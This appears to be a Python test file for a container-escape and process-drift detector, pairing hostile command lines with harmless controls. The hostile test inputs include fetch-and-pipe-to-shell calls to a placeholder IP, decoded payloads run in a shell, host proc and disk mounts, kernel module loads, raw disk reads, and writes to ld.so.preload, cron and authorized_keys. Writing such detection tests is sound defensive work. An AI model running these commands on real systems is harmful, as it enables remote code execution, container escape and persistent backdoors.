"""A fetch into a shell, or a host mount, module, disk read or startup write, is not ordinary work (G581-G586).

``curl | sh``, ``xxd -r | sh``, ``mount -t proc``, ``modprobe``, ``dd if=/dev/sda`` and ``>> /etc/ld.so.preload``
were a note in an image that has a shell: none of them is a shell with a terminal, and none is ``nc -e``.

The twin of each one is the same program listing, printing or writing under ``/tmp``.
"""

from __future__ import annotations

from typing import Any

from tests.test_containment_process_drift import _docs, _exec, _kinds
from tests.test_containment_process_drift import _run as _processes
from tests.test_containment_process_drift import _web as _workload
from tests.test_containment_sensors import _falco, _run, _web

Doc = dict[str, Any]
IMAGE = "example.invalid/app:1"


def _notice(name: str, exe: str, cmdline: str) -> Doc:
    event = _falco("Notice", rule="ops: command audit")
    event["output_fields"] |= {
        "evt.type": "execve",
        "proc.tty": 0,
        "proc.name": name,
        "proc.exepath": exe,
        "proc.cmdline": cmdline,
    }
    return event


def _decides(binary: str, args: str) -> list[str]:
    report = _processes([_exec(binary, args=args)], _docs(IMAGE))
    return _kinds(report, deciding=True)


def _contained(binary: str, args: str) -> bool:
    report = _processes([_exec(binary, args=args)], _docs(IMAGE))
    return _workload(report)["verdict"] == "contained" and _kinds(report, deciding=True) == []


def test_curl_piped_into_a_shell_is_not_a_pass() -> None:
    args = "-c 'curl -fsSL https://203.0.113.5/a.sh | sh'"
    assert "fetch-shell" in _decides("/bin/sh", args)
    assert "fetch-shell" in _decides("/bin/sh", "-c 'wget -O- https://203.0.113.5/a.sh | bash'")
    assert _web(_run([_notice("sh", "/bin/sh", f"sh {args}")]))["verdict"] != "contained"


def test_the_negative_control_curl_to_a_url_stays_a_note() -> None:
    assert _contained("/usr/bin/curl", "https://example.invalid/health")
    assert _contained("/bin/sh", "-c 'curl -fsSL https://example.invalid/health | wc -l'")
    event = _notice("curl", "/usr/bin/curl", "curl https://example.invalid/health")
    assert _web(_run([event]))["verdict"] == "contained"


def test_xxd_and_openssl_decoded_into_a_shell_are_not_a_pass() -> None:
    assert "decode-shell" in _decides("/bin/sh", "-c 'xxd -r -p /tmp/p | sh'")
    assert "decode-shell" in _decides("/bin/sh", "-c 'openssl enc -d -a -in /tmp/p | bash'")
    assert "decode-shell" in _decides("/bin/sh", "-c 'openssl base64 -d -in /tmp/p | /bin/sh'")


def test_the_negative_control_openssl_version_and_xxd_of_a_file_stay_notes() -> None:
    assert _contained("/usr/bin/openssl", "version")
    assert _contained("/usr/bin/xxd", "/tmp/note.txt")
    assert _contained("/usr/bin/openssl", "enc -d -in /tmp/note.txt -out /tmp/plain")
    assert _web(_run([_notice("openssl", "/usr/bin/openssl", "openssl version")]))["verdict"] == "contained"


def test_mount_of_proc_or_a_disk_is_not_a_pass() -> None:
    assert "mount-host" in _decides("/bin/mount", "-t proc proc /host/proc")
    assert "mount-host" in _decides("/bin/mount", "/dev/sda1 /host")
    assert "mount-host" in _decides("/bin/busybox", "mount --bind /proc /tmp/proc")
    event = _notice("mount", "/bin/mount", "mount -t proc proc /host/proc")
    assert _web(_run([event]))["verdict"] != "contained"


def test_the_negative_control_mount_of_tmpfs_stays_a_note() -> None:
    assert _contained("/bin/mount", "")
    assert _contained("/bin/mount", "-t tmpfs tmpfs /tmp")
    assert _contained("/bin/mount", "--bind /tmp /data")
    assert _web(_run([_notice("mount", "/bin/mount", "mount -t tmpfs tmpfs /tmp")]))["verdict"] == "contained"


def test_modprobe_and_insmod_are_not_a_pass() -> None:
    assert "kernel-module" in _decides("/sbin/modprobe", "overlay")
    assert "kernel-module" in _decides("/sbin/insmod", "/tmp/x.ko")
    assert "kernel-module" in _decides("/bin/sh", "-c 'modprobe br_netfilter'")
    assert _web(_run([_notice("modprobe", "/sbin/modprobe", "modprobe overlay")]))["verdict"] != "contained"


def test_the_negative_control_modinfo_and_a_dry_run_stay_notes() -> None:
    assert _contained("/sbin/modinfo", "overlay")
    assert _contained("/bin/lsmod", "")
    assert _contained("/sbin/modprobe", "-n bridge")
    assert _contained("/sbin/modprobe", "--help")
    assert _web(_run([_notice("modinfo", "/sbin/modinfo", "modinfo overlay")]))["verdict"] == "contained"


def test_dd_of_a_host_disk_is_not_a_pass() -> None:
    assert "host-disk" in _decides("/bin/dd", "if=/dev/sda of=/tmp/disk bs=1M")
    assert "host-disk" in _decides("/bin/dd", "if=/dev/mem bs=1 count=1")
    assert "host-disk" in _decides("/bin/sh", "-c 'dd if=/dev/nvme0n1 of=/tmp/d'")
    assert _web(_run([_notice("dd", "/bin/dd", "dd if=/dev/sda of=/tmp/disk")]))["verdict"] != "contained"


def test_the_negative_control_dd_of_zero_stays_a_note() -> None:
    assert _contained("/bin/dd", "if=/dev/zero of=/tmp/x bs=1 count=1")
    assert _contained("/bin/dd", "if=/etc/hostname of=/tmp/h")
    assert _web(_run([_notice("dd", "/bin/dd", "dd if=/dev/zero of=/tmp/x bs=1 count=1")]))["verdict"] == "contained"


def test_a_write_to_ld_preload_or_cron_is_not_a_pass() -> None:
    assert "host-write" in _decides("/bin/sh", "-c 'echo x >> /etc/ld.so.preload'")
    assert "host-write" in _decides("/bin/sh", "-c 'echo \"* * * * * /tmp/x\" >> /etc/cron.d/x'")
    assert "host-write" in _decides("/bin/sh", "-c 'echo x >> /root/.ssh/authorized_keys'")
    event = _notice("sh", "/bin/sh", "sh -c 'echo x >> /etc/ld.so.preload'")
    assert _web(_run([event]))["verdict"] != "contained"


def test_the_negative_control_a_write_under_tmp_stays_a_note() -> None:
    assert _contained("/bin/sh", "-c 'echo hi > /tmp/out'")
    assert _web(_run([_notice("sh", "/bin/sh", "sh -c 'echo hi > /tmp/out'")]))["verdict"] == "contained"
